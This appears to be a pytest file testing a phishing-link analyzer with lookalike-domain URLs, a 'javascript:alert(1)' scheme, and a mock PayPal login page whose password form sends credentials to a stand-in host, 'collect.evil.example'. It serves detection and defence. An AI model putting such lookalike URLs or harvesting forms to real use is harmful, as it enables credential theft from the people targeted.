import httpx
import pytest

from skywatch.osint.fetch import SafeFetcher
from skywatch.osint.links import analyze, registered_domain, static_indicators


def ids(url):
    return {i.id for i in static_indicators(url)[1]}


@pytest.mark.parametrize("url,expected", [
    ("https://paypal.com.secure-login.example/verify", {"brand_in_subdomain", "credential_bait"}),
    ("https://paypa1.com/", {"brand_lookalike"}),
    ("https://xn--pypal-4ve.com/", {"punycode", "mixed_script", "brand_lookalike"}),  # Cyrillic 'а' in pаypal
    ("https://paypal-account-update.com/", {"brand_lookalike"}),
    ("https://micros0ft.co.uk/", {"brand_lookalike"}),
    ("https://www.paypal.com@203.0.113.9/login", {"userinfo"}),
    ("http://192.0.2.10/a", {"ip_host", "no_tls"}),
    ("https://bit.ly/abc", {"shortener"}),
    ("javascript:alert(1)", {"dangerous_scheme"}),
    ("https://a.b.c.d.example.xyz/", {"deep_subdomains", "risky_tld"}),
])
def test_static_flags(url, expected):
    assert expected <= ids(url), ids(url)


@pytest.mark.parametrize("url", ["https://www.paypal.com/signin", "https://pineapple.com/", "https://apply.com/",
                                 "https://accounts.google.com/", "https://www.amazon.co.uk/", "https://github.com/x"])
def test_no_brand_false_positives(url):
    assert not ids(url) & {"brand_lookalike", "brand_in_subdomain", "mixed_script", "userinfo"}, ids(url)


def test_registered_domain():
    assert registered_domain("a.b.example.co.uk") == "example.co.uk" and registered_domain("x.y.example.com") == "example.com"


def _fetcher(routes):
    def handler(req):
        return routes[(req.headers["host"], req.url.path)]()
    return SafeFetcher(lambda h: ["93.184.215.14"], httpx.MockTransport(handler))


def test_shortener_chain_meta_refresh_and_offsite_password_form():
    page = b"""<html><head><title>PayPal: Log in</title></head><body>
      <form action="https://collect.evil.example/p"><input name=u><input type=password name=p></form>
      <script>if(x){window.location.href='/x'}</script></body></html>"""
    routes = {("bit.ly", "/abc"): lambda: httpx.Response(301, headers={"location": "https://landing.example/go"}),
              ("landing.example", "/go"): lambda: httpx.Response(200, headers={"content-type": "text/html"},
                                                                 content=b'<meta http-equiv="refresh" content="0; url=https://paypal-verify.example/login">'),
              ("paypal-verify.example", "/login"): lambda: httpx.Response(200, headers={"content-type": "text/html; charset=utf-8"}, content=page)}
    rep = analyze("https://bit.ly/abc", fetcher=_fetcher(routes))
    assert rep.shortener and rep.final_url == "https://paypal-verify.example/login"
    assert [h["status"] for h in rep.chain] == [301, 200, "meta-refresh", 200]
    got = {i.id for i in rep.indicators}
    assert {"cross_domain_redirect", "password_form_offsite", "js_redirect", "brand_lookalike"} <= got
    assert rep.page["title"] == "PayPal: Log in" and rep.risk == "high"


def test_redirect_into_private_network_is_reported_not_followed():
    routes = {("bit.ly", "/x"): lambda: httpx.Response(302, headers={"location": "http://192.168.0.1/admin"})}
    rep = analyze("https://bit.ly/x", fetcher=_fetcher(routes))
    assert rep.error and "non-public" in rep.error and any(i.id == "blocked_target" for i in rep.indicators)


def test_offline_mode_and_userinfo_never_fetched():
    def boom(req):
        raise AssertionError("must not fetch")
    f = SafeFetcher(lambda h: ["93.184.215.14"], httpx.MockTransport(boom))
    assert analyze("https://paypa1.com/", fetch=False, fetcher=f).risk == "high"
    assert analyze("https://paypal.com@evil.example/", fetcher=f).risk == "high"


def test_unresolvable_is_not_called_blocked():
    def nx(h):
        raise OSError("Name or service not known")
    rep = analyze("https://gone.example/", fetcher=SafeFetcher(nx, httpx.MockTransport(lambda r: httpx.Response(200))))
    assert {i.id for i in rep.indicators} >= {"unresolvable"} and "blocked_target" not in {i.id for i in rep.indicators}
